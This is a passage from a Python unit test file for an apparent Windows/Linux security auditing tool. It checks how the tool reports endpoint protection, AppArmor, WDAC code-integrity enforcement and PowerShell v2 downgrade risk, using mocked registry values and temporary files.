        })
        by_el = {r["element"]: r for r in lin_sum["rows"]}
        self.assertEqual(by_el["Endpoint Protection"]["status"], "None")
        self.assertEqual(by_el["Endpoint Protection"]["reference"], "No AV / EDR")
        self.assertEqual(by_el["Endpoint Protection"]["result"], "N/A")
        self.assertNotIn("Elevation Prompt", by_el)
        self.assertEqual(by_el["Access Control (MAC)"]["status"], "Enforced")
        self.assertEqual(by_el["Access Control (MAC)"]["reference"], "AppArmor")
        self.assertEqual(by_el["Access Control (MAC)"]["result"], "Pass")
        self.assertEqual(_SUMMARY_SECTION_MAP["Access Control (MAC)"], "endpoint_security")

        # 7. Credential Guard cleanly removed from CredentialIntegrity, SummaryReport, and HTML map
        from secuditor.credential_integrity import CredentialIntegrityAudit
        from secuditor.summary_report import MITRE_MAP

        self.assertFalse(hasattr(CredentialIntegrityAudit, "check_credential_guard"))
        self.assertNotIn("Credential Guard", MITRE_MAP)
        self.assertNotIn("Credential Guard", _SUMMARY_SECTION_MAP)

        # 8. EndpointSecurity: Win11 24H2-26H2 WDAC UMCI enforcement & PSv2 GAC assembly check
        with tempfile.TemporaryDirectory() as td:
            cip_dir = os.path.join(td, "System32", "CodeIntegrity", "CiPolicies", "Active")
            os.makedirs(cip_dir)
            for idx in range(3):
                with open(os.path.join(cip_dir, f"policy_{idx}.cip"), "wb") as fh:
                    fh.write(b"cip")

            def _missing_key(*_args, **_kwargs):
                raise FileNotFoundError("not found")

            fake_winreg = types.SimpleNamespace(
                KEY_READ=0x20019,
                KEY_WOW64_64KEY=0x0100,
                HKEY_LOCAL_MACHINE=object(),
                OpenKey=_missing_key,
            )
            with (
                patch.dict(os.environ, {"SystemRoot": td}, clear=False),
                patch.dict(sys.modules, {"winreg": fake_winreg}),
            ):
                # UMCI=0 with KMCI=2 and 3 inbox .cip files -> Not Enforced (not Enforced!)
                res_off = SecuritySettingsAudit._windows_application_control(umci_status=0, kmci_status=2)
                self.assertTrue(res_off.startswith("Not Enforced (WDAC: User-Mode Off (3 inbox/kernel policies)"))
                # UMCI=1 -> Audit Only
                res_aud = SecuritySettingsAudit._windows_application_control(umci_status=1, kmci_status=2)
                self.assertTrue(res_aud.startswith("Audit Only (WDAC: Audit Only (3 policies)"))
                # UMCI=2 -> Enforced
                res_enf = SecuritySettingsAudit._windows_application_control(umci_status=2, kmci_status=2)
                self.assertTrue(res_enf.startswith("Enforced (WDAC: Enforced (3 policies)"))

            # PSv2 registry="2.0" + .NET 2.0 present, but GAC DLL absent (Win11 25H2/26H2) -> Absent
            def _ps_reg(_root, _key, val_name):
                if val_name == "PowerShellVersion":
                    return "2.0"
                if val_name == "Install":
                    return 1
                return None

            with (
                patch.dict(os.environ, {"SystemRoot": td}, clear=False),
                patch("secuditor.endpoint_security.read_registry_value", side_effect=_ps_reg),
            ):
                ps_absent = SecuritySettingsAudit._windows_powershell_hardening()
                self.assertIn("PSv2: Absent", ps_absent)
                self.assertTrue(ps_absent.startswith("Default"))

            # When GAC DLL actually exists -> Downgrade Risk (PSv2: Installed)
            gac_dir = os.path.join(
                td, "assembly", "GAC_MSIL", "System.Management.Automation", "1.0.0.0__31bf3856ad364e35"
            )
            os.makedirs(gac_dir)
            with open(os.path.join(gac_dir, "System.Management.Automation.dll"), "wb") as fh:
                fh.write(b"MZ")
            with (
                patch.dict(os.environ, {"SystemRoot": td}, clear=False),
                patch("secuditor.endpoint_security.read_registry_value", side_effect=_ps_reg),
            ):
                ps_present = SecuritySettingsAudit._windows_powershell_hardening()
                self.assertIn("PSv2: Installed", ps_present)
                self.assertTrue(ps_present.startswith("Downgrade Risk"))


if __name__ == "__main__":
    unittest.main()
